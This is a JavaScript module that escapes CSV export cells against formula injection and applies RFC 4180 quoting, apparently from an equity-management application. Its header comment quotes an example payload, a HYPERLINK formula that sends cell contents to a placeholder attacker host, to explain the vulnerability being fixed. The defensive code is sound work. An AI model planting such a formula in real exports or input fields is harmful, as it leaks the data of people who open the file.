'use strict';

/**
 * Shared CSV cell encoding — the single place this codebase escapes a value
 * that will be written into a `text/csv` download.
 *
 * Issue #1268: four independent hand-rolled CSV builders existed
 * (`controllers/exportController.js`, `controllers/waterfallAnalysisController.js`,
 * `controllers/fundraiseModelController.js`,
 * `services/equityPlanReportService.js::_convertToCSV`). Only the first escaped
 * anything at all, and none defended against CSV/formula injection (CWE-1236):
 * a stakeholder, share class or document named `=HYPERLINK("https://attacker/?v="&A1,"x")`
 * landed verbatim in the file, and executed in the spreadsheet of whichever
 * founder/admin later opened the export.
 *
 * Two distinct concerns, handled in the correct order:
 *
 *  1. Formula neutralisation (security). A cell whose first character is one a
 *     spreadsheet treats as the start of an expression — `=`, `+`, `-`, `@`, or
 *     a leading tab/CR, per OWASP's CSV Injection guidance — is prefixed with a
 *     single quote so the application renders it as literal text.
 *
 *  2. RFC 4180 quoting (correctness). A cell containing a comma, double quote,
 *     CR or LF is wrapped in double quotes with inner quotes doubled, so it
 *     cannot break out of its column. This is what made
 *     `equityPlanReportService._convertToCSV` corrupt the column alignment of
 *     every subsequent row whenever a value held a literal comma (a `notes`
 *     field, or a name like "Smith, Jr.").
 *
 * Numbers and booleans are intentionally left alone: a bare `-5` or `-0.5` is a
 * legitimate negative number, not an injection vector, and quoting/prefixing it
 * would corrupt real financial columns. Only *strings* are neutralised, which is
 * exactly the attacker-reachable surface (free-text names, titles, notes).
 */

/** Characters that make a spreadsheet parse a cell as a formula/expression. */
const FORMULA_PREFIXES = ['=', '+', '-', '@', '\t', '\r'];

/**
 * Neutralise a formula-leading string WITHOUT applying RFC 4180 quoting.
 *
 * For call sites that hand their rows to a real CSV serialiser (`csv-stringify`)
 * or that already quote every field themselves. Those get structural escaping
 * right but deliberately do not touch formula prefixes — serialisers must not
 * alter cell *content* — so the guard has to be applied to the value first.
 *
 * @param {*} value
 * @returns {*} The value, with a `'` prefix if it is a formula-leading string.
 */
function neutralizeFormula(value) {
  if (typeof value !== 'string' || value.length === 0) return value;
  return FORMULA_PREFIXES.includes(value[0]) ? `'${value}` : value;
}

/**
 * Neutralise a single CSV cell value.
 *
 * @param {*} value - Raw value from storage or user input.
 * @returns {string} A cell safe to concatenate into a CSV row.
 */
function csvCell(value) {
  if (value === null || value === undefined) return '';

  // Real numbers/booleans are never a formula — emit them verbatim so negative
  // amounts and percentages stay machine-readable.
  if (typeof value === 'number' || typeof value === 'boolean') {
    return String(value);
  }

  let str = typeof value === 'object' ? JSON.stringify(value) : String(value);

  // 1. Formula neutralisation, before quoting, so the `'` ends up inside the
  //    quoted field rather than outside it.
  str = neutralizeFormula(str);

  // 2. RFC 4180 quoting.
  if (str.includes(',') || str.includes('"') || str.includes('\n') || str.includes('\r')) {
    return `"${str.replace(/"/g, '""')}"`;
  }

  return str;
}

/**
 * Join an array of raw cell values into one escaped CSV row.
 *
 * @param {Array<*>} cells
 * @returns {string}
 */
function csvRow(cells) {
  return (Array.isArray(cells) ? cells : []).map(csvCell).join(',');
}

module.exports = { csvCell, csvRow, neutralizeFormula, FORMULA_PREFIXES };
